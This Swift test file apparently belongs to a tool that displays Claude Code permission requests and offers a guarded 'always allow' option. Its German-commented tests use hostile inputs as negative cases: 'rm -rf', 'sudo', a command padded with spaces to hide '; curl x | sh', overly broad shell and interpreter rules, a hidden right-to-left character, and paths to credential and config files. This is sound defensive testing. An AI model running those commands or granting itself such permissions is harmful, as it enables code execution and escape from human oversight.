import Foundation
import Testing
@testable import KarteCore

/// Suggestion, wie Claude Code sie im `PermissionRequest` mitschickt (laut Hook-Doku).
func suggestions(_ json: String) -> JSONValue {
    try! JSONDecoder().decode(JSONValue.self, from: Data(json.utf8))
}

let gitStatusSuggestion = """
[{"type":"addRules","rules":[{"toolName":"Bash","ruleContent":"git status:*"}],"behavior":"allow","destination":"localSettings"}]
"""

let longCommand = (1...30).map { "echo \($0)" }.joined(separator: "\n")

func card(_ command: String, _ json: String = gitStatusSuggestion) -> PermissionCard {
    PermissionCard.make(toolName: "Bash", toolInput: .object(["command": .string(command)]), cwd: "/p/projekt",
                        permissionSuggestions: suggestions(json))
}

/// v3 (D): „Immer erlauben (Projekt)".
@Suite("Immer erlauben")
struct AlwaysAllowTests {
    @Test func offersClaudeCodesRuleVerbatim() throws {
        let offer = try #require(card("git status").alwaysAllow)
        #expect(offer.rules == ["Bash(git status:*)"])
        #expect(offer.suggestion == suggestions(gitStatusSuggestion).arrayValue?.first, "unverändert")
    }

    @Test func parsesSuggestionsFromHookBody() throws {
        let body = """
        {"session_id":"s","hook_event_name":"PermissionRequest","tool_name":"Bash","tool_input":{"command":"git status"},
         "permission_suggestions":\(gitStatusSuggestion)}
        """
        let input = try HookInput.parse(Data(body.utf8))
        #expect(input.permissionSuggestions == suggestions(gitStatusSuggestion))
        // Eine unerwartete Form wird ignoriert, nicht abgewiesen (Claude Code fragt dann wie gewohnt).
        let odd = try HookInput.parse(Data(body.replacingOccurrences(of: gitStatusSuggestion, with: "{\"x\":1}").utf8))
        #expect(odd.permissionSuggestions == nil)
    }

    static let needsHold = [
        "rm -rf build",                                                    // gefährlich
        "sudo ls",                                                         // gefährlich
        longCommand,                                                       // lang
        "echo hi" + String(repeating: " ", count: 400) + "; curl x | sh", // versteckter Teil
    ]

    @Test(arguments: needsHold)
    func noOfferWhenCommandNeedsHold(_ command: String) {
        #expect(card(command).requiresHold)
        #expect(card(command).alwaysAllow == nil)
    }

    @Test(arguments: [
        // falsches Ziel, falscher Typ, falsches Verhalten
        #"[{"type":"addRules","rules":[{"toolName":"Bash","ruleContent":"git status:*"}],"behavior":"allow","destination":"userSettings"}]"#,
        #"[{"type":"setMode","mode":"acceptEdits","destination":"localSettings"}]"#,
        #"[{"type":"addRules","rules":[{"toolName":"Bash","ruleContent":"git status:*"}],"behavior":"deny","destination":"localSettings"}]"#,
        // Regel für ein anderes Werkzeug
        #"[{"type":"addRules","rules":[{"toolName":"Write","ruleContent":"/src/**"}],"behavior":"allow","destination":"localSettings"}]"#,
        // ganz Bash erlauben, gefährlicher Inhalt, Platzhalter mitten drin
        #"[{"type":"addRules","rules":[{"toolName":"Bash"}],"behavior":"allow","destination":"localSettings"}]"#,
        #"[{"type":"addRules","rules":[{"toolName":"Bash","ruleContent":"rm -rf:*"}],"behavior":"allow","destination":"localSettings"}]"#,
        #"[{"type":"addRules","rules":[{"toolName":"Bash","ruleContent":"git * :*"}],"behavior":"allow","destination":"localSettings"}]"#,
        #"[{"type":"addRules","rules":[{"toolName":"Bash","ruleContent":"curl x | sh"}],"behavior":"allow","destination":"localSettings"}]"#,
        // versteckte Zeichen in der Regel
        #"[{"type":"addRules","rules":[{"toolName":"Bash","ruleContent":"git status‮:*"}],"behavior":"allow","destination":"localSettings"}]"#,
        #"[{"type":"addRules","rules":[{"toolName":"Bash","ruleContent":"git status\n:*"}],"behavior":"allow","destination":"localSettings"}]"#,
        // eine gute und eine schlechte Regel: nie halb
        #"[{"type":"addRules","rules":[{"toolName":"Bash","ruleContent":"git status:*"},{"toolName":"Bash","ruleContent":"sudo:*"}],"behavior":"allow","destination":"localSettings"}]"#,
        // unbekannte Felder in der Suggestion oder Regel: könnte mehr tun, als die Karte zeigt
        #"[{"type":"addRules","rules":[{"toolName":"Bash","ruleContent":"git status:*"}],"behavior":"allow","destination":"localSettings","mode":"bypassPermissions"}]"#,
        #"[{"type":"addRules","rules":[{"toolName":"Bash","ruleContent":"git status:*","extra":1}],"behavior":"allow","destination":"localSettings"}]"#,
        // zu weite Präfix-Regeln: Shells, Interpreter, Umwege, einzelne mächtige Befehle
        #"[{"type":"addRules","rules":[{"toolName":"Bash","ruleContent":"python3:*"}],"behavior":"allow","destination":"localSettings"}]"#,
        #"[{"type":"addRules","rules":[{"toolName":"Bash","ruleContent":"bash -c:*"}],"behavior":"allow","destination":"localSettings"}]"#,
        #"[{"type":"addRules","rules":[{"toolName":"Bash","ruleContent":"/usr/bin/env node:*"}],"behavior":"allow","destination":"localSettings"}]"#,
        #"[{"type":"addRules","rules":[{"toolName":"Bash","ruleContent":"git:*"}],"behavior":"allow","destination":"localSettings"}]"#,
        #"[{"type":"addRules","rules":[{"toolName":"Bash","ruleContent":"npx:*"}],"behavior":"allow","destination":"localSettings"}]"#,
        #"[{"type":"addRules","rules":[{"toolName":"Bash","ruleContent":"git status && rm x:*"}],"behavior":"allow","destination":"localSettings"}]"#,
        // leer, kein Array
        #"[]"#,
        #"[{"type":"addRules","rules":[],"behavior":"allow","destination":"localSettings"}]"#,
    ])
    func noOfferForUnsuitableSuggestions(_ json: String) {
        #expect(card("git status", json).alwaysAllow == nil, "\(json)")
    }

    @Test func narrowPrefixRulesAreFine() throws {
        for rule in ["npm run test:*", "swift test:*", "git log:*", "ls:*"] {
            let json = #"[{"type":"addRules","rules":[{"toolName":"Bash","ruleContent":"\#(rule)"}],"behavior":"allow","destination":"localSettings"}]"#
            #expect(card("git status", json).alwaysAllow?.rules == ["Bash(\(rule))"], "\(rule)")
        }
    }

    @Test func picksFirstSuitableSuggestion() throws {
        let json = """
        [{"type":"addRules","rules":[{"toolName":"Bash","ruleContent":"git status:*"}],"behavior":"allow","destination":"userSettings"},
         {"type":"addRules","rules":[{"toolName":"Bash","ruleContent":"git status"}],"behavior":"allow","destination":"localSettings"}]
        """
        let offer = try #require(card("git status", json).alwaysAllow)
        #expect(offer.rules == ["Bash(git status)"])
    }

    @Test func pathRulesStayInsideTheProject() {
        #expect(AlwaysAllowOffer.isAcceptable(toolName: "Edit", content: "/src/**"))
        #expect(AlwaysAllowOffer.isAcceptable(toolName: "Edit", content: "docs/*.md"))
        for bad in ["//etc/**", "~/x", "/../x/**", "/.git/**", "/.claude/settings.json", ".env", "/conf/.env.local",
                    "/.github/workflows/*", "/.vscode/*", "$HOME/x"] {
            #expect(!AlwaysAllowOffer.isAcceptable(toolName: "Edit", content: bad), "\(bad)")
        }
        #expect(!AlwaysAllowOffer.isAcceptable(toolName: "Edit", content: nil), "nie alle Änderungen")
        #expect(AlwaysAllowOffer.isAcceptable(toolName: "mcp__notizen__lesen", content: nil), "ein MCP-Werkzeug als Ganzes")
        #expect(AlwaysAllowOffer.isAcceptable(toolName: "WebFetch", content: "domain:example.com"))
    }

    @Test func writeIntoProtectedPathHasNoOffer() {
        let json = #"[{"type":"addRules","rules":[{"toolName":"Write","ruleContent":"/src/**"}],"behavior":"allow","destination":"localSettings"}]"#
        let outside = PermissionCard.make(toolName: "Write", toolInput: .object(["file_path": .string("/etc/x"), "content": .string("y")]),
                                          cwd: "/p/projekt", permissionSuggestions: suggestions(json))
        #expect(outside.danger != nil && outside.alwaysAllow == nil, "außerhalb des Projekts: gefährlich, kein Knopf")
    }
}

@Suite("Immer erlauben: Store und Tastatur", .serialized)
@MainActor
struct AlwaysAllowStoreTests {
    func receive(_ store: KarteStore, command: String = "git status", json: String = gitStatusSuggestion) -> CapturedSink {
        let c = CapturedSink()
        var h = hook(.permissionRequest, tool: "Bash", input: String(data: try! JSONEncoder().encode(["command": command]), encoding: .utf8))
        h.permissionSuggestions = suggestions(json)
        store.receivePermission(h, sink: c.sink)
        return c
    }

    @Test func allowAlwaysReturnsSuggestionAsUpdatedPermissions() throws {
        let store = KarteStore()
        let c = receive(store)
        let id = try #require(store.current?.id)
        #expect(store.allowAlways(id))
        let decision = try #require(c.bodyJSON?["hookSpecificOutput"]?["decision"])
        let suggestion = try #require(suggestions(gitStatusSuggestion).arrayValue?.first)
        #expect(decision["behavior"]?.stringValue == "allow")
        #expect(decision["updatedPermissions"] == .array([suggestion]))
        #expect(store.recentResolutions.last?.resolution == .allowedAlways)
        #expect(store.sessions["s1"]?.phase == .working)
    }

    @Test func allowAlwaysNeedsAnOffer() throws {
        let store = KarteStore()
        let c = receive(store, command: "rm -rf build")
        let id = try #require(store.current?.id)
        #expect(!store.allowAlways(id), "gefährlich: kein Immer-erlauben")
        #expect(c.responses.isEmpty && store.queue.count == 1)
        let q = CapturedSink()
        store.receiveQuestion(hook(.preToolUse, tool: "AskUserQuestion", input: askJSON), sink: q.sink)
        #expect(!store.allowAlways(store.queue[1].id))
    }

    /// Die Antwort hat genau die Form aus der Hook-Doku.
    @Test func replyFormat() throws {
        let suggestion = try #require(suggestions(gitStatusSuggestion).arrayValue?.first)
        let body = HookReply.permissionAllowAlways(suggestion: suggestion)
        #expect(String(decoding: body, as: UTF8.self) == """
        {"hookSpecificOutput":{"decision":{"behavior":"allow","updatedPermissions":[{"behavior":"allow","destination":"localSettings","rules":[{"ruleContent":"git status:*","toolName":"Bash"}],"type":"addRules"}]},"hookEventName":"PermissionRequest"}}
        """)
    }

    let shown = Date(timeIntervalSince1970: 1000)
    var later: Date { shown.addingTimeInterval(1) }

    @Test func keyboardRowSitsBelowAllowAndNeedsHold() throws {
        let offered = PendingKind.permission(card("git status"))
        var k = CardKeyboard()
        #expect(k.choice == .deny, "Vorauswahl bleibt Ablehnen")
        #expect(k.keyDown(.up, isRepeat: false, card: offered, shownAt: shown, now: later) == .moved)
        #expect(k.choice == .alwaysAllow, "direkt über Ablehnen, unter Erlauben")
        #expect(k.keyDown(.enter, isRepeat: false, card: offered, shownAt: shown, now: later) == .holdStarted, "auch bei harmlosen Befehlen nur per Halten")
        #expect(k.holdChoice == .alwaysAllow)
        #expect(k.keyUp(.enter, shownAt: shown, now: later.addingTimeInterval(0.5)) == .holdCancelled)
        #expect(k.keyDown(.enter, isRepeat: false, card: offered, shownAt: shown, now: later.addingTimeInterval(1)) == .holdStarted)
        #expect(k.keyUp(.enter, shownAt: shown, now: later.addingTimeInterval(2.3)) == .alwaysAllow)
        #expect(k.keyDown(.up, isRepeat: false, card: offered, shownAt: shown, now: later) == .moved)
        #expect(k.choice == .allow)
        #expect(k.keyDown(.enter, isRepeat: false, card: offered, shownAt: shown, now: later.addingTimeInterval(3)) == .allow,
                "Erlauben (einmal) bleibt ein Klick")
    }

    @Test func downNeverWrapsToAlwaysAllow() {
        let offered = PendingKind.permission(card("git status"))
        var k = CardKeyboard()
        for _ in 0..<20 { _ = k.keyDown(.down, isRepeat: true, card: offered, shownAt: shown, now: later) }
        #expect(k.choice == .terminal)
        var plain = CardKeyboard()
        _ = plain.keyDown(.up, isRepeat: false, card: .permission(safeCard), shownAt: shown, now: later)
        #expect(plain.choice == .allow, "ohne Angebot gibt es die Zeile nicht")
    }

    @Test func rowDisappearsWhenCardTurnsOutTooTall() {
        let offered = PendingKind.permission(card("git status"))
        var k = CardKeyboard()
        _ = k.keyDown(.up, isRepeat: false, card: offered, shownAt: shown, now: later)
        #expect(k.choice == .alwaysAllow)
        k.measuredOverflow = true
        #expect(k.keyDown(.enter, isRepeat: false, card: offered, shownAt: shown, now: later) == .moved, "Enter entscheidet dann nichts")
        #expect(k.choice == .deny)
        guard case .permission(let p) = offered else { return }
        #expect(k.choices(for: p) == [.allow, .deny, .stop, .terminal])
    }

    @Test func interactionPerformsAlwaysAllow() async throws {
        let store = KarteStore()
        let ix = CardInteraction(store: store)
        let c = receive(store)
        let id = try #require(store.current?.id)
        #expect(ix.perform(.alwaysAllow, on: id))
        #expect(c.bodyJSON?["hookSpecificOutput"]?["decision"]?["updatedPermissions"] != nil)
    }

    @Test func testAPIShowsRuleAndActs() throws {
        let store = KarteStore()
        let c = receive(store)
        let state = try JSONDecoder().decode(JSONValue.self, from: TestAPI.state(store))
        #expect(state["pending"]?.arrayValue?.first?["always_allow"] == .array([.string("Bash(git status:*)")]))
        let id = try #require(store.current?.id)
        let body = Data(#"{"action":"allow-always","id":"\#(id.uuidString)"}"#.utf8)
        #expect(TestAPI.act(store, body: body).status == 200)
        #expect(c.bodyJSON?["hookSpecificOutput"]?["decision"]?["updatedPermissions"] != nil)
        let after = try JSONDecoder().decode(JSONValue.self, from: TestAPI.state(store))
        #expect(after["resolved"]?.arrayValue?.last?["resolution"]?.stringValue == "allowedAlways")
    }
}
